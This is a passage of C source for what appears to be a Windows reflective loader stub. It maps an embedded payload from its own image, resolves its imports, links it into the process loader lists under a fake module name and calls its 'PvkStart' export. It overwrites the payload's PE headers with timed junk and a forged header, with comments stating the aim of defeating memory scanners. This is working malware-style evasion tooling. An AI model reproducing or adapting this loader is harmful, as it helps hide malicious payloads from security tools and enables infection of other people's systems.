    /* section headers starting at 0x60 + 24 + 0xF0 = 0x168 */
    unsigned char *sh = base + 0x168;
    for (int k = 0; k < nsec_out * 40; k++) sh[k] = 0;


    for (int k = 0; k < nsec_out; k++) {
        unsigned char *h = sh + 40*k;
        for (int c = 0; c < 8 && tab[k].nm[c]; c++) h[c] = (unsigned char)tab[k].nm[c];
        *(unsigned int *)(h + 8)  = tab[k].vsz;
        *(unsigned int *)(h + 12) = tab[k].va;
        *(unsigned int *)(h + 16) = tab[k].vsz;
        *(unsigned int *)(h + 20) = hdr_size + 0x200 * k;   /* past the header block */
        *(unsigned int *)(h + 36) = tab[k].ch;
    }

    *(unsigned int *)(base + 0x3C) = 0x60;
    
}

/* ---- header eraser: deterministic garbage, then a lazy re-wipe loop ---- */


static IMG g_meta;
static LDR_ENTRY_MIN *g_ent;
static int g_stomp = 1;
static unsigned char *g_erase_base = 0;
static unsigned int   g_erase_len = 0;
static DWORD WINAPI erase_thread(void *p)
{
    (void)p;
    HANDLE ef = CreateFileA("C:\\tmp\\pavokwi\\erase.txt", GENERIC_WRITE, FILE_SHARE_READ, 0, CREATE_ALWAYS, 0, 0);
    DWORD ew;

    EL("thread start\r\n");
    unsigned char *b = g_erase_base;
    unsigned int n = g_erase_len;
    /* pattern pass, paced so a scanner sampling now reads junk not zeros */
    EL("pattern begin\r\n");
    for (unsigned int i = 0; i < n; i += 4) {
        *(unsigned int *)(b + i) = 0xC0DEC0DEu ^ (i * 2654435761u);
        if ((i & 0xFF) == 0) Sleep(1);
    }
    EL("pattern done\r\n");
    Sleep(40);                       /* hold the junk window open */
    for (unsigned int pass = 0; pass < 2; pass++) {
        for (unsigned int i = 0; i < n; i += 8) *(unsigned long long *)(b + i) = 0;
        Sleep(15);
    }
    EL("zeros begin\r\n");
    for (unsigned int i = 0; i < n; i++) b[i] = 0;
    EL("zeros done\r\n");
    Sleep(10);
    EL("stomp begin\r\n");
    if (g_stomp) stomp_header(b, &g_meta);
    EL("stomp done\r\n");
    EL("A\r\n");
    g_erase_left = 0;
    EL("B\r\n");
    return 0;
}


#define MAXSEC 64
int main(void)
{
    g_f = CreateFileA("C:\\tmp\\pavokwi\\log.txt", GENERIC_WRITE, FILE_SHARE_READ, 0, CREATE_ALWAYS, 0, 0);
    logmsg("stub up");

    HMODULE self = 0;
    GetModuleHandleExA(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS | GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
                       (LPCSTR)&main, &self);

    unsigned char *q = (unsigned char *)self + 0x1000;
    unsigned char *end = (unsigned char *)self + 0x300000;
    unsigned char *found = 0;
    for (; q + 12 < end; q++)
        if (q[0]=='P'&&q[1]=='V'&&q[2]=='K'&&q[3]=='I') { found = q + 8; break; }
    if (!found) { logmsg("marker missing"); return 1; }

    IMG meta = {0}; void *entry = 0; int exact = 1;
    unsigned char *img = map_pe(found, &meta, &entry, &exact);
    if (!img) return 2;
    logmsg("mapped %p meta.size %u entry %p", img, meta.size, entry);
    {
        MEMORY_BASIC_INFORMATION q;
        VirtualQuery(img, &q, sizeof q);
        logmsg("map st=%lx ty=%lx pr=%lx", q.State, q.Type, q.Protect);
    }

    if (g_used_image) logmsg("SEC_IMAGE - loader relocated");
    else if (!exact) do_reloc(img, found);
    else logmsg("exact base - no reloc");

    /* 1. bind imports from saved RVA (headers still readable for the names) */
    if (!fix_imports(img, &meta)) { logmsg("imports failed"); return 3; }
    logmsg("imports resolved");

    /* 2. TLS callbacks - they need working IAT */
    apply_prot(img, &meta);   /* SEC_COMMIT maps RW; entry/TLS need exec */
    run_tls(img, &meta);

    /* 3. register unwind data */
    add_unwind(img, &meta);
    FlushInstructionCache(GetCurrentProcess(), img, meta.size);

    /* 3b. real protections per section - no more blanket RWX */
    /* register on the loader lists before the header dies */
    AddVectoredExceptionHandler(1, pvk_veh);
    if (1) {   /* always link: the hash insert is what makes GetModuleHandle(self) work */
    g_baseidx = find_base_index();
    logmsg("main gb=%p", g_baseidx);
    g_ef = CreateFileA("C:\\tmp\\pavokwi\\erase.txt", GENERIC_WRITE, FILE_SHARE_READ, 0, CREATE_ALWAYS, 0, 0);
    g_ent = (LDR_ENTRY_MIN *)VirtualAlloc(0, sizeof(LDR_ENTRY_MIN), MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
    if (g_ent) {
        link_module(img, meta.size, L"pvk.dll", g_ent);
        g_ent->EntryPoint = img + meta.prev_va;
    } }
    DWORD hdr_old = 0;
    VirtualProtect(img, meta.prev_off, PAGE_READONLY, &hdr_old);   /* header = R only */

    /* 4. destroy the headers: the eraser does pattern -> zeros itself */
    g_meta = meta;
    VirtualProtect(img, meta.prev_off, PAGE_READWRITE, &hdr_old);
    {   unsigned int lfe = *(unsigned int *)(img + 0x3C);
        g_export_rva = *(unsigned int *)(img + lfe + 24 + 112 + 0);
        g_export_sz  = *(unsigned int *)(img + lfe + 24 + 112 + 4);
        logmsg("export dir captured rva=%x size=%x", g_export_rva, g_export_sz);
    }
    g_erase_base = img;
    g_erase_len  = meta.prev_off;
    g_erase_left = 1;
    if (getenv("PVK_NOERASE")) {
        logmsg("eraser skipped");
    } else {
        if (getenv("PVK_THREAD")) {
            HANDLE th = CreateThread(0, 0, erase_thread, 0, 0, 0);
            if (th) { CloseHandle(th); logmsg("erase thread started"); }
            else { logmsg("CreateThread failed %lu - inline", GetLastError()); erase_thread(0); }
        } else {
            erase_thread(0);                 /* PEB is already linked; stay on this stack */
            logmsg("erase done (inline)");
        g_ef = INVALID_HANDLE_VALUE;
        }
    }
    logmsg("eraser armed on %u bytes", meta.prev_off);

    logmsg("imports+TLS+unwind done BEFORE erase");

    /* let the eraser + stomp finish first */
    for (int w = 0; w < 600 && g_erase_left; w++) Sleep(5);
    logmsg("erase+stomp finished");
    { DWORD o2 = 0; VirtualProtect(img, meta.prev_off, PAGE_READONLY, &o2); }

    typedef BOOL (WINAPI *PFN)(void *, void *);
    /* resolve "PvkStart" from the stored export directory: linkers put exports in
       alphabetical (or declaration) order, so a fixed RVA is wrong as soon as a
       payload exports more than one name.  Fall back to PVK_ENTRY. */
    unsigned char *dm = 0;
    if (g_export_rva) {
        unsigned char *ed = img + g_export_rva;
        unsigned int nnam = *(unsigned int *)(ed + 0x18), anam = *(unsigned int *)(ed + 0x20);
        unsigned int afun = *(unsigned int *)(ed + 0x1C), aord = *(unsigned int *)(ed + 0x24);
        const char *want = "PvkStart";
        for (unsigned int i = 0; i < nnam && !dm; i++) {
            const char *en = (const char *)(img + *(unsigned int *)(img + anam + i * 4));
            unsigned int k = 0;
            while (want[k] && en[k] == want[k]) k++;
            if (!want[k]) {
                unsigned short o = *(unsigned short *)(img + aord + i * 2);
                unsigned int rva = *(unsigned int *)(img + afun + o * 4);
                if (rva) dm = img + rva;
            }
        }
        logmsg("resolved PvkStart -> %p (export_rva=%x)", dm, g_export_rva);
    }
    if (!dm) dm = img + PVK_ENTRY;
    {   unsigned int lf3 = *(unsigned int *)(img + 0x3C);
        unsigned int er3 = *(unsigned int *)(img + lf3 + 24 + 112 + 0);
        unsigned int es3 = *(unsigned int *)(img + lf3 + 24 + 112 + 4);
        logmsg("post-erase exportdir rva=%x size=%x e_lfanew=%x", er3, es3, lf3);
    }
    logmsg("precheck GMH=%p GPA=%p", (void*)GetModuleHandleA("peb95.dll"), (void*)GetProcAddress((HMODULE)img, "PvkStart"));
    if (0) logmsg("calling PvkStart %p", dm);
    if (g_imp_first) iat_shim(g_imp_first);
    logmsg("calling PvkStart %p", dm);
    BOOL ok = ((PFN)dm)((void *)img, (void *)(uintptr_t)g_export_rva);
    logmsg("PvkStart returned %d", ok);

    logmsg("payload returned");
    /* the payload has returned, but its threads may not have: wait a moment, then
       close the section so DELETE_ON_CLOSE can remove the temp file */
    Sleep(500);
    pvk_temp_cleanup();
    Sleep(2000);
    return 0;
}
